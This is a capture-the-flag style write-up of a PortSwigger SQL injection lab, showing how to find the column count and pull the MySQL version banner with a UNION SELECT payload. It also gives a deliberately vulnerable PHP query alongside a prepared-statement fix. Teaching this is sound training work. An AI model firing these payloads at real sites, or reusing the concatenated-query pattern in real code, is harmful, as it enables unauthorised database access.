# -PortSwigger-Lab-SQL-Injection-Attack-Querying-the-Database-Type-and-Version-on-MySQL-and-Microsoft

## 📌 Lab Overview
- **Vulnerability Category:** SQL Injection (SQLi)
- **Vulnerability Type:** In-band SQL Injection (UNION-based)
- **Target Platform:** PortSwigger Web Security Academy
- **Difficulty:** Practitioner
- **Database Engine:** MySQL / Microsoft SQL Server

---

## 🎯 Objective
Determine the database type and version by injecting a `UNION`-based SQL query into the product category filter, forcing the application to display the database version banner on the webpage.

---

## 🔍 Vulnerability Analysis
The target web application filters products based on the `category` GET parameter:
```sql
SELECT name, description FROM products WHERE category = 'Pets' AND released = 1;

Because user input inside the category parameter is concatenated directly into the dynamic SQL query without sanitization or parameterization, an attacker can break out of the string literal, determine the column layout, and execute arbitrary SQL queries via UNION SELECT.
⚔️ Exploitation Methodology & Step-by-Step Walkthrough
Step 1: Determine Column Count

To perform a successful UNION attack, the injected query must return the exact same number of columns as the original query. We use ORDER BY incrementally:

        

text

/filter?category=Pets'+ORDER+BY+1--+-
/filter?category=Pets'+ORDER+BY+2--+-
/filter?category=Pets'+ORDER+BY+3--+-

    ORDER BY 1: Returns 200 OK.
    ORDER BY 2: Returns 200 OK.
    ORDER BY 3: Causes an internal database error (500 Internal Server Error) or breaks the page.

Conclusion: The query selects exactly 2 columns.
Step 2: Database-Specific Syntax Consideration (MySQL vs. Oracle/PostgreSQL)

In MySQL:

    Comments can be denoted using # (%23 in URL) or -- (double dash followed by a space).
    Unlike Oracle, MySQL does not require a dummy table (like FROM dual).
    The database version is queried using the global variable @@version.

Step 3: Crafting the Exploit Payload

We craft a UNION SELECT query with 2 columns, injecting @@version into one column and NULL into the other:

        

sql

Pets' UNION SELECT @@version, NULL#

URL-Encoded Injection Request:

        

http

GET /filter?category=Pets'+UNION+SELECT+@@version,+NULL%23 HTTP/1.1
Host: [LAB_SUBDOMAIN].web-security-academy.net
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0

🏆 Result & Impact

    Database Version Retrieved: 8.0.42-0ubuntu0.20.04.1
    The database version string was reflected directly onto the page within the product display container.
    Lab status changed to: Congratulations, you solved the lab!

🛡️ Remediation

Prevent SQL Injection by utilizing parameterized queries (Prepared Statements) rather than dynamic string formatting.
Vulnerable Code Example (PHP/PDO):

        

php

// VULNERABLE
$category = $_GET['category'];
$query = "SELECT name, description FROM products WHERE category = '$category' AND released = 1";
$db->query($query);

Secure Code Example (PHP/PDO):

        

php// SECURE
$category = $_GET['category'];
$stmt = $db->prepare('SELECT name, description FROM products WHERE category = :category AND released = 1');
$stmt->execute(['category' => $category]);
$results = $stmt->fetchAll();
